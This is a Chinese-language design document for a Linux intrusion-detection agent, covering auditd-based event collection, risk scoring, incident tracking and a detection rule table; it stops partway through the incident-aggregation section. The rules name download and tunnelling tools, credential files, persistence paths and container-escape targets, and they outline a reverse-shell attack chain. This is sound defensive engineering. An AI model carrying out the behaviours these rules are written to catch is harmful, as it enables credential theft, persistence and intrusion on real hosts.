# 入侵行为检测与入侵节点定位改造方案

> 版本：**v1.1**（2026-12-28，基于 v1.1 评审意见修订）
> 适用范围：`linux_Sentinel_Sec` 的采集层、行为规则引擎、入侵节点聚合、告警状态机、服务端存储与展示。
> 关联代码：`internal/behavior/`、`internal/agent/`、`internal/containers/`、`internal/model/`、`internal/server/`、`internal/web/`、`internal/config/`、`config.yaml`。
>
> **修订记录（v1.0 → v1.1）**
> 1. 检测目标从"服务进程派生了什么"扩展为"**服务进程启动了什么 + 服务进程自身发生了什么异常行为**"，新增服务进程自身行为监测模块。
> 2. 新增独立 **FileEvent**（文件操作）与 **NetEvent**（网络连接）事件模型，不再以 `/proc/<pid>/fd` 轮询和定时 `/proc/net` 快照作为完整方案。
> 3. 统一物理机 / 虚拟机 / 容器的事件模型与规则引擎；明确虚机需独立 Agent。
> 4. 引入 **ProcessKey = HostID + PID + StartTime** 解决 PID 复用；区分 ContainerID / ContainerKey / EventID / CorrelationKey / IncidentID。
> 5. Incident 状态机改为 **Open / Ongoing / Quiet / Unknown / Closed**，容器消失、进程退出、采集失败一律不得自动关闭。
> 6. 指纹不再长期复用为入侵事件身份：同一容器不同时间的两次攻击产生两个独立 Incident，通过 CorrelationKey 关联历史。
> 7. 基线学习期照常执行全部高危规则；基线只能降级，不能抑制告警。
> 8. 限流不得丢弃 Critical / High 证据；重复事件聚合时保留首次/最后时间、次数与 EventID 列表。
> 9. 新增采集健康状态（各采集源状态、降级、丢失事件数、最后成功时间），并随心跳上报。
> 10. 规则体系改为"发现行为 → 风险评分 → 确定入口 → 关联攻击链"，不再把所有 shell 派生永久定为 Critical；新增 BEH-021~029。
> 11. 技术选型明确：主线保持纯 Go 标准库，**auditd 解析优先**，eBPF 作为独立 build tag 的可选增强，不作为 P0 前置。
> 12. 实施优先级与测试场景按 v1.1 重排（P0/P1/P2 与 26 项验收场景）。

---

## 1. 背景与目标

### 1.1 目标

**核心目标：运行中的物理机 / 虚机 / 容器里，一旦出现入侵行为，第一时间发现，并定位到入侵节点，还原攻击链、保留证据、可靠告警。**

这里的"入侵行为"包含两类：

1. **派生行为**：服务进程（nginx / php-fpm / java / tomcat / mysqld / redis / 业务进程……）启动了正常不该启动的子进程；
2. **自身行为**：服务进程**自己**（不产生子进程）做了异常的事——写敏感文件、加载异常模块、建立可疑外联、出现可执行匿名内存映射、身份变化、访问不符合角色的路径。

"入侵节点"指攻击链的入口点：

- 是**哪个服务进程**被利用；
- 被利用后**派生/执行了什么**，或**自身做了什么**；
- 发生在**哪台主机、哪个虚机、哪个容器**；
- **什么时间、以什么用户、命令行是什么、碰了哪个文件、连向哪里**；
- 由该入口衍生出的**完整行为链**（`nginx → sh → curl → 落地脚本 → 执行 → 反弹外联` 或 `php-fpm 直接写 webshell`）。

### 1.2 明确不做（本阶段边界）

- 容器/镜像资产台账、镜像 Digest/Tag 监测、容器配置基线 diff；
- 容器重启、重建、删除、IP 变化等生命周期事件与资产历史；
- 攻击者入侵后新建容器/虚机、横向扩散追踪（后续阶段）；
- 宿主机全量文件完整性基线（FIM）、K8s 元数据补全、告警通知渠道；
- 数据库 SQL 语义级审计（后续通过数据库审计日志补充）。

### 1.3 设计原则

1. **入口优先**：告警必须能回答"谁被利用、从哪来"；找不到入口的孤立事件记为行为信号，不强行升级为节点。
2. **多信号判断**：进程关系 + 命令行 + 文件操作 + 网络连接 + 身份变化 + 服务角色 + 容器上下文综合评分，不单凭命令名定罪。
3. **事件驱动、快照兜底**：短命进程/短连接/瞬时文件写入靠 auditd（或 eBPF）事件捕获；`/proc` 快照保留作状态补充与校验。
4. **身份唯一**：进程用 `ProcessKey = HostID + PID + StartTime`；事件/关联/入侵三级标识分离。
5. **证据完整**：高危事件不因限流、容器消失、进程退出、采集失败而丢失。
6. **采集降级可见**：采集源失效必须显式上报，不允许"静默失明"。
7. **基线只降误报、不绕检测**：高危规则永远执行。
8. **低开销、可降级、零依赖主线**：纯 Go 标准库可编译运行；auditd 为主，eBPF 可选。

---

## 2. 核心概念与数据模型

### 2.1 身份体系（分层，互不混用）

| 标识 | 定义 | 稳定性 | 用途 |
|---|---|---|---|
| **HostID** | `agent_id` + `/etc/machine-id`（缺失时用 agent_id） | 主机生命周期内稳定 | 资产与事件归属 |
| **ProcessKey** | `HostID + PID + StartTime`（`/proc/<pid>/stat` 第 22 字段） | 进程生命周期内唯一 | 进程链、文件/网络事件关联、防 PID 复用 |
| **ContainerID** | 运行时容器 ID（64/12 位 hex） | 随容器重建变化 | 当前实例上下文、`/proc` 归属 |
| **ContainerKey** | `runtime + pod + name`（逻辑身份，不含 ID/IP/PID） | 重建后通常不变 | 关联、展示、CorrelationKey 组成 |
| **EventID** | 单次行为事件唯一 ID：`<source>-<hash(rule|processKey|object|timeMs|seq)>` | 一次性 | 事件入库幂等、证据去重 |
| **CorrelationKey** | `HostID + ContainerKey + ServiceKey`（服务进程 comm + 业务角色） | 较稳定 | 关联同一主机/容器/服务的相关事件与历史 Incident |
| **IncidentID** | 一次具体入侵事件：`inc-<hash(CorrelationKey + entryEventID)>` | 一次性 | 告警与处置单元；同一容器不同时间的两次攻击是**两个** Incident |

**规则**：`EventID ≠ IncidentID ≠ CorrelationKey`。长期稳定的 CorrelationKey 只用于"把同一容器/服务的多次入侵串起来看"，绝不直接当作一次入侵事件的 ID。

```go
type ProcessKey struct {
    HostID    string `json:"host_id"`
    PID       int    `json:"pid"`
    StartTime uint64 `json:"start_time"`
}

type ContainerRef struct {
    ID      string `json:"id,omitempty"`      // 当前实例 ID（上下文，不进 CorrelationKey）
    ShortID string `json:"short_id,omitempty"`
    Name    string `json:"name,omitempty"`    // 容器名（可能重复，仅作逻辑身份之一）
    Runtime string `json:"runtime,omitempty"`
    Pod     string `json:"pod,omitempty"`
    Key     string `json:"key,omitempty"`     // runtime|pod|name
}
```

### 2.2 统一事件模型

所有运行环境（物理机 / 虚机 / 容器）共用以下事件结构，只由采集源不同。

```go
// ExecEvent 进程执行事件。
type ExecEvent struct {
    EventID   string        `json:"event_id"`
    Time      time.Time     `json:"time"`
    Proc      ProcessKey    `json:"proc"`
    PPID      int           `json:"ppid"`
    PGID      int           `json:"pgid,omitempty"`
    UID       int           `json:"uid"`
    EUID      int           `json:"euid"`
    Comm      string        `json:"comm"`
    Exe       string        `json:"exe"`
    Cmdline   string        `json:"cmdline"` // 上报前脱敏
    Cwd       string        `json:"cwd,omitempty"`
    Container *ContainerRef `json:"container,omitempty"`
    Source    string        `json:"source"` // proc-host / proc-container / auditd / ebpf
    ExitCode  int           `json:"exit_code,omitempty"` // 采集源支持时填充，未知为 -1
}

// FileEvent 文件操作事件（独立采集，不依赖命令行与 /proc/fd 轮询）。
type FileEvent struct {
    EventID   string        `json:"event_id"`
    Time      time.Time     `json:"time"`
    Proc      ProcessKey    `json:"proc"`
    PPID      int           `json:"ppid,omitempty"`
    UID       int           `json:"uid"`
    Exe       string        `json:"exe,omitempty"`
    Comm      string        `json:"comm,omitempty"`
    Path      string        `json:"path"`      // 规范化绝对路径
    Operation string        `json:"operation"` // create / write / open_write / unlink / rename / chmod / truncate
    Success   bool          `json:"success"`   // 操作成功(true) / 尝试失败(false)
    OldPath   string        `json:"old_path,omitempty"` // rename 源路径
    Container *ContainerRef `json:"container,omitempty"`
    Source    string        `json:"source"` // auditd / ebpf
}

// NetEvent 网络连接事件（连接建立/接受/监听）。
type NetEvent struct {
    EventID    string        `json:"event_id"`
    Time       time.Time     `json:"time"`
    Proc       ProcessKey    `json:"proc"`
    PPID       int           `json:"ppid,omitempty"`
    Exe        string        `json:"exe,omitempty"`
    Comm       string        `json:"comm,omitempty"`
    Proto      string        `json:"proto"`      // tcp / tcp6 / udp / udp6
    LocalIP    string        `json:"local_ip"`
    LocalPort  int           `json:"local_port"`
    RemoteIP   string        `json:"remote_ip,omitempty"`
    RemotePort int           `json:"remote_port,omitempty"`
    Direction  string        `json:"direction"`  // outbound / inbound / listen
    State      string        `json:"state"`      // established / syn_sent / closed
    Success    bool          `json:"success"`
    Container  *ContainerRef `json:"container,omitempty"`
    Source     string        `json:"source"`     // auditd / ebpf / proc-snapshot
}
```

### 2.3 服务进程自身状态快照

用于捕捉"没有子进程、没有文件事件、没有连接事件"的自身异常（内存马、模块加载、权限变化）：

```go
// ProcState 服务进程自身状态快照（只对服务角色进程采集）。
type ProcState struct {
    Proc        ProcessKey
    Comm        string
    Container   *ContainerRef
    UID, EUID   int
    CapEff      string
    Cwd         string
    Exe         string
    MappedFiles []string // /proc/<pid>/maps 中带路径的映射（.so、jar、插件等）
    AnonExec    []string // 可执行匿名映射段（r-xp 且无 inode / memfd:）
    OpenWrite   []string // /proc/<pid>/fd 中写模式打开的关键路径（仅敏感路径）
    ObservedAt  time.Time
}
```

### 2.4 行为信号与入侵节点

```go
// Signal 规则命中的行为信号（发现行为，不等于最终定级）。
type Signal struct {
    EventID    string        `json:"event_id"`
    Time       time.Time     `json:"time"`
    RuleID     string        `json:"rule_id"`   // BEH-001 ...
    Pattern    string        `json:"pattern,omitempty"`
    Kind       string        `json:"kind"`      // entry / behavior / file / net / self / health
    Proc       *ProcessKey   `json:"proc,omitempty"`
    Container  *ContainerRef `json:"container,omitempty"`
    Title      string        `json:"title"`
    Detail     string        `json:"detail,omitempty"`
    Evidence   []Evidence    `json:"evidence,omitempty"`
    MITRE      string        `json:"mitre,omitempty"`
    BaseScore  int           `json:"base_score"` // 规则基础分
    Score      int           `json:"score"`      // 多信号综合分
    Severity   string        `json:"severity"`   // 由 Score 映射
}

// IntrusionNode 入侵节点：一次具体入侵事件（Incident）。
type IntrusionNode struct {
    IncidentID     string        `json:"incident_id"`     // 一次具体入侵
    CorrelationKey string        `json:"correlation_key"` // 主机+容器逻辑身份+服务
    Fingerprint    string        `json:"fingerprint"`     // 事件去重指纹（不等于 IncidentID）
    AgentID        string        `json:"agent_id"`
    Hostname       string        `json:"hostname"`
    Container      *ContainerRef `json:"container,omitempty"`
    State          string        `json:"state"` // open / ongoing / quiet / unknown / closed
    Severity       string        `json:"severity"`
    Score          int           `json:"score"`
    EntryRule      string        `json:"entry_rule"`
    EntryTitle     string        `json:"entry_title"`
    ServiceProc    *ProcRef      `json:"service_proc,omitempty"` // 被利用的服务进程
    EntryProc      *ProcRef      `json:"entry_proc,omitempty"`   // 入口行为进程（自身行为时即服务进程）
    FirstSeen      time.Time     `json:"first_seen"`
    LastSeen       time.Time     `json:"last_seen"`
    Count          int           `json:"count"`
    Chain          []ProcNode    `json:"chain"`  // 根进程 → 入口进程
    Signals        []Signal      `json:"signals"` // 时间线（含入口与后续行为）
    Network        []NetEvent    `json:"network,omitempty"`
    Files          []FileEvent   `json:"files,omitempty"`
    Evidence       []Evidence    `json:"evidence,omitempty"`
    DataComplete   bool          `json:"data_complete"` // 本轮采集是否完整
    StateReason    string        `json:"state_reason,omitempty"`
    ClosedBy       string        `json:"closed_by,omitempty"` // manual / remediated
    ClosedAt       time.Time     `json:"closed_at,omitempty"`
}
```

---

## 3. 现状盘点（已有 / 缺口）

| 能力 | 现状 | 位置 | 判定 |
|---|---|---|---|
| 进程快照 + 差分 | 10s 读 `/proc/<pid>/{stat,status,cmdline}`，差分出新进程套规则 | `internal/behavior/behavior.go:403` | 已有，漏短命进程 |
| 父子链规则 | BEH-001/002/003：Web/DB 服务派生 shell、下载工具、解释器内联代码 | `behavior.go:188` | 已有，只覆盖派生行为 |
| 新进程规则 | BEH-004/005/006：可写目录执行、已删除 exe、命令行特征 | `behavior.go:256`、`patterns.go:16` | 已有，规则粒度粗 |
| 进程链还原 | 沿 PPID 向上找，最多 8 层 | `behavior.go:346` | 父进程退出即断链；PID 未配 StartTime |
| 容器归属 | 可从 `/proc/<pid>/cgroup` 解析容器 ID/运行时/Pod | `containers.go:139` `classifyCgroup` | 行为事件未使用 |
| 行为事件模型 | 仅规则/标题/目标/详情/链 | `model/agent.go:72` | 缺容器、网络、文件、事件类型、评分 |
| 异常状态机 | 指纹去重，open 一次，连续 3 轮未检出 resolve | `agent/anomaly.go:79-169` | 一次性事件被当状态；采集失败误恢复 |
| 行为指纹 | 规则+父/子进程名+exe+整条归一化命令行 | `agent/anomaly.go:269` | 命令行参数/多容器导致漂移或错误合并 |
| 容器网络连接 | 5 分钟快照读 `/proc/<pid>/net/*` + fd 反查 | `containers.go:332` | 短连接漏，无连接事件 |
| 文件操作采集 | 无；仅命令行特征与 `/proc/fd` 瞬时检查 | — | **缺失** |
| 服务进程自身行为 | 无（不分析 maps / 加载模块 / 写文件 / 身份变化） | — | **缺失** |
| 采集健康状态 | 无；采集失败与"无异常"无法区分 | — | **缺失** |
| 命令行脱敏 | 原样截取 300 字符上报 | `behavior.go:104-106` | **缺失** |
| 行为事件持久化 | 仅异常状态表 + 内存事件环（≤512） | `agent.go:263` | 无完整事件日志 |

**结论**：v1.0 的四层改造仍然有效，但还需补三块：**服务进程自身行为监测、FileEvent / NetEvent 独立采集、身份分层与采集健康**。

---

## 4. 总体架构

```mermaid
flowchart LR
  subgraph 采集源
    S1[/proc 进程快照<br/>宿主 10s / 容器 1-2s/]
    S2[auditd 日志解析<br/>execve / openat / connect<br/>P0 主采集]
    S3[eBPF tracepoint<br/>可选 build tag / P1]
    S4[/proc 服务进程状态<br/>maps / fd / status/]
  end
  S1 --> E[统一事件模型<br/>ExecEvent / FileEvent / NetEvent / ProcState]
  S2 --> E
  S3 --> E
  S4 --> E
  E --> C[上下文解析<br/>ProcessKey / 容器归属 / 父链墓碑 / 服务角色]
  C --> R[规则引擎 + 多信号评分<br/>BEH-001~029]
  R --> G[Incident 聚合<br/>EventID → CorrelationKey → IncidentID]
  G --> ST[状态机<br/>Open/Ongoing/Quiet/Unknown/Closed]
  ST --> H[采集健康与降级状态]
  ST --> U[上报 /api/v1/agent/incident]
  U --> D[服务端存储 + 幂等]
  D --> W[Web 入侵节点时间线]
```

统一检测逻辑：

```
物理服务器进程 ─┐
虚拟机内部进程 ─┼──> 统一事件模型 ──> 统一规则引擎 ──> 入侵节点
容器内部进程 ───┘
```

- 物理服务器：Agent 直接采集；
- 虚拟机：虚机内部安装独立 Agent（只装宿主机 Agent 拿不到虚机内部进程行为）；
- 容器：宿主机 Agent 通过 `/proc`、cgroup、namespace 从外部识别容器进程，容器内不装 Agent；
- 同一套规则适用于宿主机进程与容器进程，仅上下文（`ContainerRef`）不同。

---

## 5. 详细改造项

### 5.1 统一采集层

#### 5.1.1 进程执行事件（ExecEvent）

- **保留 `/proc` 快照**（宿主机 10s、容器 1–2s 只扫容器 PID），用于当前状态与兜底。
- **auditd 为主采集源**（P0）：
  - 宿主机规则：`-a always,exit -F arch=b64 -S execve -k sentinel_exec`（及 `arch=b32`）；
  - 解析 `/var/log/audit/audit.log`：按 `msg=audit(<ts>:<seq>)` 聚合同一事件的 `SYSCALL` + `EXECVE`（`a0..aN`）+ `PROCTITLE` + `CWD` 记录，输出 `ExecEvent`；
  - 字段：`pid`、`ppid`、`uid`、`euid`、`exe`、`argc`/`a*`、`success`、`exit`；
  - 无 auditd 或无权限时静默降级并置 `audit_source_status = unavailable`。
- **eBPF 为可选增强**（P1）：独立 build tag（`-tags ebpf`），预生成对象文件，不进入默认构建。
- **去重**：同一事件可能被快照与 audit 同时看到，按 `ProcessKey + exe + 启动时间秒级` 去重；audit 事件信息更全，优先保留。
- **父链墓碑**：`Engine` 维护 `graveyard map[ProcessKey]Proc`，保留 5 分钟（上限 5000 条 LRU）；父进程退出后仍可还原 `service → sh → curl` 链。
- **PID 复用防护**：所有进程 map 的 key 改为 `ProcessKey`（`pid + startTime`），不再用裸 `pid`。当前 `Engine.prev` 已是 `procKey{pid,start}`，需扩展到事件、Incident、墓碑与 socket 映射全链路。

#### 5.1.2 文件操作事件（FileEvent，新增）

- 采集源：
  - **auditd 文件监控**（P0）：按高价值路径配置 `-w` 规则，解析 `openat/open/openat2`（写标志 `O_WRONLY|O_RDWR|O_CREAT|O_TRUNC`）、`unlink/unlinkat`、`rename/renameat`、`chmod/fchmodat`、`write`（可选），结合 `PATH` 记录还原路径、`success` 区分尝试与成功；
  - **eBPF**（P1，可选）：`sys_enter_openat`/`sys_exit_openat`、`vfs_write`、`vfs_unlink` 等 tracepoint；
  - **不用 `/proc/<pid>/fd` 轮询作为完整方案**（仅作服务进程状态快照的辅助，见 5.1.4）。
- 监控路径（先高价值、后业务目录，不做全盘）：

```text
/etc/passwd  /etc/shadow  /etc/group  /etc/gshadow
/etc/sudoers  /etc/sudoers.d/
/etc/ssh/sshd_config  /etc/ssh/authorized_keys  ~/.ssh/authorized_keys
/etc/cron.d/  /etc/crontab  /var/spool/cron/
/etc/systemd/system/  /etc/rc.local
/etc/ld.so.preload  /etc/ld.so.conf.d/
```

- 业务目录按服务角色追加（来自 `sysinfo.DetectRoles` 与配置）：
  - Web：`/var/www`、`/usr/share/nginx/html`、`/opt/*/webapps`、项目目录；
  - MySQL/MariaDB：数据目录、`plugin_dir`、`/etc/mysql/`；
  - Redis：`dir` 持久化目录、`/etc/redis/`；
  - Java/Tomcat：部署目录、`lib/`、`webapps/`。
- 事件关联：`FileEvent.Proc` 为 `ProcessKey`，再补 `ContainerRef`；同一 Incident 内自动挂到对应节点。
- 限流与容量：只监控配置路径，单源事件队列上限 4096，溢出计入 `lost_events` 并置降级。

#### 5.1.3 网络连接事件（NetEvent，新增）

- 采集源：
  - **auditd `connect`**（P0）：`-a always,exit -F arch=b64 -S connect -F key=sentinel_net`，解析 `SOCKADDR`（AF_INET/AF_INET6 的地址与端口）、`success`/`exit`，得到进程发起的 `outbound` 连接；`accept`/`accept4` 可得到 `inbound`；
  - **eBPF**（P1，可选）：`tcp_connect`、`inet_csk_accept`、`udp_sendmsg` 等，补连接结果与方向；
  - **`/proc/net` 定时快照**保留，作为补充与校验（容器连接现状）。
- 关联 PID、`ProcessKey`、容器身份；短连接（毫秒级）由事件源捕获，不再依赖扫描间隔。
- 方向与状态：`outbound / inbound / listen`，`established / syn_sent / closed`（audit 只能拿到发起，结果由 eBPF 或快照补）。

#### 5.1.4 服务进程自身状态快照（ProcState，新增）

只对**服务角色进程**（Web/DB/缓存/中间件，复用并扩展 `webServiceProcs`/`dbServiceProcs`）采集，周期与宿主机快照一致（容器内跟随容器高频）：

| 数据 | 来源 | 检测用途 |
|---|---|---|
| 加载的库/模块 | `/proc/<pid>/maps` 带路径映射 | 新增 `.so`/插件（尤其 `/tmp`、数据目录、`plugin_dir`）→ BEH-023/026 |
| 可执行匿名映射 | `/proc/<pid>/maps` 中 `r-xp` 且无 inode / `memfd:` | 内存马、无文件加载 → BEH-024 |
| 写模式打开的文件 | `/proc/<pid>/fd` + `fdinfo` 的 `flags` | 辅助文件事件，覆盖 audit 缺失场景 → BEH-021 |
| 身份/权限 | `/proc/<pid>/status` 的 `Uid/Gid/CapEff` | 进程运行期身份变化 → BEH-025 |
| 工作目录/可执行路径 | `cwd`、`exe` | 访问不符合角色的路径 |
| 子进程集合 | `/proc/<pid>/task/*/children` | 交叉校验 ExecEvent |

- 开销控制：仅服务进程（单机通常 < 100 个），每进程 maps 读取上限 1MB、fd 上限 512；周期内 diff 只保留变化项。
- 快照局限：只能看到"存活期间"的状态；进程内短暂加载后卸载的库靠 audit/eBPF 补充（P1）。

#### 5.1.5 采集源健康与降级（新增）

```go
type SourceStatus struct {
    State     string    `json:"state"` // ok / degraded / unavailable / disabled
    Reason    string    `json:"reason,omitempty"`
    Events    int64     `json:"events,omitempty"`
    LastEvent time.Time `json:"last_event,omitempty"`
}

type CollectStatus struct {
    ProcessSource SourceStatus `json:"process_source"`
    FileSource    SourceStatus `json:"file_source"`
    NetworkSource SourceStatus `json:"network_source"`
    AuditSource   SourceStatus `json:"audit_source"`
    EBPFSource    SourceStatus `json:"ebpf_source"`
    Degraded      bool         `json:"collect_degraded"`
    LostEvents    int64        `json:"lost_events"`
    LastSuccess   time.Time    `json:"last_success_time"`
}
```

- 每个采集源维护：是否在运行、最近事件时间、丢弃/溢出计数、最近错误原因。
- 心跳（`Heartbeat`）携带 `CollectStatus`；服务端在主机卡片与总览显示"监测降级/部分失明"。
- **任一采集源失效时**：
  - 对应域的事件缺失不得解释为"攻击停止"；
  - 相关 Incident 状态转 `unknown`，不自动关闭；
  - 产生 `BEH-029` 采集源异常信号（P0）。

#### 5.1.6 技术选型结论

| 能力 | P0 默认（纯 Go 标准库） | P1 可选增强 |
|---|---|---|
| 进程执行 | `/proc` 快照 + auditd `execve` | eBPF `sched_process_exec` |
| 文件操作 | auditd 路径监控（openat/unlink/rename/chmod） | eBPF `openat`/`write`/`unlink` |
| 网络连接 | auditd `connect`/`accept` + `/proc/net` 快照 | eBPF `tcp_connect`/`accept` |
| 服务自身状态 | `/proc/<pid>/maps`、`fd`、`status` 快照 | eBPF mmap/加载跟踪 |

> 理由：auditd 在所有主流发行版可用、纯文本日志可离线解析、无编译依赖；eBPF 需要额外依赖与内核版本要求，作为增强而非前置。

### 5.2 上下文解析层

- **容器归属**：导出 `containers.ResolveCgroup(cg) (id, runtime, pod, ok)` 与 `ResolvePID(pid) *ContainerRef`，带缓存（TTL 30s，`ProcessKey` 校验防 PID 复用）；名称/镜像从本轮 `Discover` 或 Docker API 缓存补齐。
- **服务角色画像**：扩展服务进程集合（web：`nginx/openresty/apache2/httpd/php-fpm/node/java/tomcat/gunicorn/uvicorn/uwsgi/dotnet`；db：`mysqld/mariadbd/postgres/mongod/redis-server/tidb-server/tikv-server/clickhouse-server/elasticsearch`；中间件：`rabbitmq-server/kafka/zookeeper`），并识别容器的 entrypoint 包装链（`docker-init → sh -c → app`），不把 entrypoint 的 `sh -c` 当入侵入口。
- **Socket 反查**：对可疑进程读 `/proc/<pid>/fd` 的 socket inode，在 `/proc/<pid>/net/{tcp,tcp6}` 匹配远端，补 `NetEvent`（快照来源）。

### 5.3 规则引擎与多信号评分

#### 5.3.1 流水线

```
发现行为（规则命中，产出 Signal）
   → 风险评分（多信号加权）
   → 确定入口（entry / service 父进程）
   → 关联攻击链（Incident 聚合）
```

**并非每个异常行为都直接生成一个独立入侵节点**：低分信号先挂到 CorrelationKey 下的观察池，同窗口内与高置信信号聚合后升级。

#### 5.3.2 多信号评分

| 信号 | 分值 |
|---|---|
| 服务进程派生可疑子进程（shell/下载/解释器/敏感操作） | +30 |
| 命令行命中高置信特征（反弹 Shell/下载执行/挖矿/无文件） | +30 |
| 服务进程写/改敏感文件（FileEvent） | +25 |
| 服务进程异常外联（NetEvent） | +20 |
| 可执行匿名内存映射 / memfd | +25 |
| 新增异常动态库/模块 | +20 |
| 进程身份异常变化（UID/EUID/CapEff） | +15 |
| 可写目录执行 / 已删除 exe | +15 |
| 容器逃逸行为 | +40 |
| 命中容器基线中的已知正常进程/父子对 | −15（仅降级，不归零） |
| 命中精确白名单 | −20（最低仍保留 low 审计记录） |

映射：`≥80 Critical`、`60–79 High`、`40–59 Medium`、`<40 Low`。规则给出 `BaseScore`，聚合时取同 Incident 内信号最高分 + 关联加分（同链多信号 +5~+15，封顶 100）。**服务进程派生 shell 不再默认 Critical**，只有在组合了下载/外联/持久化/提权等信号后才升为 Critical。

#### 5.3.3 规则清单

**入口/派生类（entry）**

| 规则 ID | 名称 | 触发 | 基础分 | ATT&CK |
|---|---|---|---|---|
| BEH-001 | 服务进程派生 Shell | 服务进程子进程为 `sh/bash/dash/zsh/busybox` 等 | 30 | T1059.004 |
| BEH-002 | 服务进程派生下载/网络工具 | `curl/wget/nc/socat/ssh/scp` | 30 | T1105 |
| BEH-003 | 服务进程派生解释器内联代码 | `python/perl/ruby/php/lua -c/-e/-r/--eval` | 30 | T1059 |
| BEH-007 | 服务进程派生敏感凭据读取 | 读 `/etc/shadow`、`~/.ssh/id_*`、`.aws/credentials`、`/proc/*/environ` | 30 | T1003 |
| BEH-008 | 服务进程派生提权操作 | `sudo/su/pkexec`、`chmod u+s`、`setcap`、写 `sudoers` | 40 | T1548 |
| BEH-009 | 服务进程派生持久化写入 | 写 `crontab`、`systemd`、`authorized_keys`、`rc.local`、`ld.so.preload` | 30 | T1053/T1098 |
| BEH-010 | 服务进程派生横向工具 | `ssh/scp/rsync/nc` 指向内网、`ssh-keygen`、改 `known_hosts` | 25 | T1021 |
| BEH-011 | 服务进程派生 webshell 落地/执行 | 写 `.php/.jsp/.jspx/.war` 到 web 目录或执行 web 目录新增脚本 | 40 | T1505.003 |
| BEH-012 | 容器内服务进程异常派生 | 容器内服务进程派生 shell/工具/解释器且不在基线内 | 30 | T1059 |
| BEH-018 | 容器逃逸行为 | `nsenter/unshare/mount`、访问 `docker.sock`、`/proc/sysrq-trigger`、`/dev/kmsg`、`release_agent` | 40 | T1611 |
| BEH-019 | 隧道/代理工具 | `socat/chisel/frp/ngrok/iodine/dnscat`、`ssh -D/-R/-L` | 25 | T1572 |

**行为信号类（behavior）**

| 规则 ID | 名称 | 触发 | 基础分 | ATT&CK |
|---|---|---|---|---|
| BEH-004 | 可写/临时目录执行 | exe 位于 `/tmp`、`/var/tmp`、`/dev/shm`、`/run`、`/dev` | 15 | T1036 |
| BEH-005 | 可执行文件已删除 | `exe` 以 ` (deleted)` 结尾 | 20 | T1070.004 |
| BEH-006 | 命令行可疑特征 | 反弹 Shell、下载执行、Base64 解码、清历史、写计划任务/公钥、LD_PRELOAD（子类型见 `patterns.go`） | 20–40 | T1059 等 |
| BEH-013 | 挖矿特征 | 矿工进程名/矿池域名/`stratum`/持续高 CPU + 矿池外联 | 35 | T1496 |
| BEH-014 | 反弹 Shell 外联 | shell/解释器进程 ESTABLISHED 到外部且端口可疑/非业务 | 35 | T1059.004/T1071 |
| BEH-015 | 无文件/内存马 | exe deleted、`memfd:`、可执行匿名映射且 exe 异常 | 25 | T1027 |
| BEH-016 | 非预期提权 | 非 root 父进程产生 UID 0 子进程，父进程不在 sudo/su/login 链 | 20 | T1068 |
| BEH-017 | 关键系统文件被写入 | 进程 fd/FileEvent 指向 `/etc/passwd`、`/etc/shadow`、`ld.so.preload`、`authorized_keys` 且写模式 | 30 | T1098/T1574 |
| BEH-020 | 容器异常网络 | 容器进程连接非业务端口/外部 IP，或新增监听端口 | 20 | T1571 |

**服务进程自身行为类（self，新增）**

| 规则 ID | 名称 | 触发 | 基础分 | ATT&CK | 优先级 |
|---|---|---|---|---|---|
| BEH-021 | 服务进程写/改敏感文件 | FileEvent：服务进程写 `/etc/*` 敏感文件、或写入不符合其角色的目录（如 mysqld 写 `/etc/cron.d`） | 30 | T1098/T1222 | P0 |
| BEH-022 | 服务进程异常外联 | NetEvent：服务进程 outbound 到非业务目标/端口（数据库业务端口、配置白名单除外） | 25 | T1071 | P0 |
| BEH-023 | 服务进程加载异常动态库/模块 | ProcState：maps 新增 `.so`（来自 `/tmp`、数据目录、插件目录，或基线外） | 25 | T1574 | P1 |
| BEH-024 | 服务进程可执行匿名内存映射 | ProcState：`r-xp` 无 inode 映射、`memfd:`、exe 已删除 | 30 | T1027 | P1 |
| BEH-025 | 服务进程身份异常变化 | ProcState：运行期 UID/EUID/GID/CapEff 变化 | 20 | T1068 | P1 |
| BEH-026 | 数据库模块/UDF 加载 | mysqld 插件目录写入 + 加载 `.so`；Redis 加载模块 `.so`（maps + 数据目录写入） | 35 | T1505 | P1 |
| BEH-027 | Web 目录异常写入 | FileEvent：非发布进程在 web 根目录创建/改写 `.php/.jsp/.jspx/.war/.asp` | 35 | T1505.003 | P0 |
| BEH-028 | 持久化文件异常修改 | FileEvent：cron/systemd/ssh 配置/authorized_keys/ld.so.preload 被非包管理进程修改 | 30 | T1053/T1098 | P0 |
| BEH-029 | 采集源异常 | 采集源 `unavailable/degraded` 超过阈值或 `lost_events` 增长 | 15（触发 `unknown` 状态） | — | P0 |

**文件事件类（file，独立 FileEvent 驱动）**

| 规则 ID | 名称 | 触发 | 基础分 | 优先级 |
|---|---|---|---|---|
| BEH-030 | 敏感路径被异常进程写入 | FileEvent 命中高价值路径，且进程不是包管理器/配置管理工具（`dpkg/rpm/apt/yum/ansible/…`） | 25 | P0 |
| BEH-031 | 服务角色业务目录异常写入 | FileEvent 写入服务业务目录且进程非该服务自身/发布工具 | 20 | P1 |
| BEH-032 | 敏感文件完整性基线偏离 | 审批初始化的敏感文件 SHA-256 与基线不一致（本地基线，不等同于抗本机 root 篡改） | 35 | P1 |
| BEH-033 | 账户/权限文件异常写入（登录身份链路） | FileEvent 写入 credential/ssh 类文件，且 audit `auid` 与进程 `uid` 不一致；附 `login_uid`/`audit_session` 证据 | 35 | P1 |
| BEH-034 | 主机时钟异常/事件时间不可信 | 墙上时间增量与单调时钟增量偏差超过 5s，或 Audit 事件时间超前本机时间超过 60s；状态进入 `collect_status.clock` 并降级采集健康 | 25 | P1 |
| BEH-035 | Agent 自身完整性/运行状态异常 | 二进制/配置文件与首次启动 SHA-256 基线不一致、StateDir 为符号链接/其他用户可写/不可写、主上报连续失败 ≥3 次；附独立健康通道上报 | 35 | P1 |

> 说明：BEH-009/017 保留为"命令行视角"的快速信号；BEH-021/027/028/030 由真实 FileEvent 驱动，证据更强，两者可同时命中并聚合。BEH-032 由 `sensitive_baseline` 独立核验产生，BEH-033 仅在登录身份可确认且与进程 uid 不一致时触发，避免 `auid` 缺失时臆测提权。BEH-034 由时钟监控产生（10 分钟冷却），事件时间基准通过 `time_source`（`audit_ts`/`agent_wall`/`agent_monotonic`）与服务端接收时间 `server_received_at` 分离。

### 5.4 Incident 聚合与身份分层

#### 5.4.1 聚合维度

同一 Incident 的判定（满足其一）：

- 同 `HostID + ContainerKey`，事件进程存在祖先/后代关系（PID/PPID + 墓碑链）；
- 同 `HostID + ContainerKey`，共享同一 `ServiceKey`（服务进程 comm + 角色）；
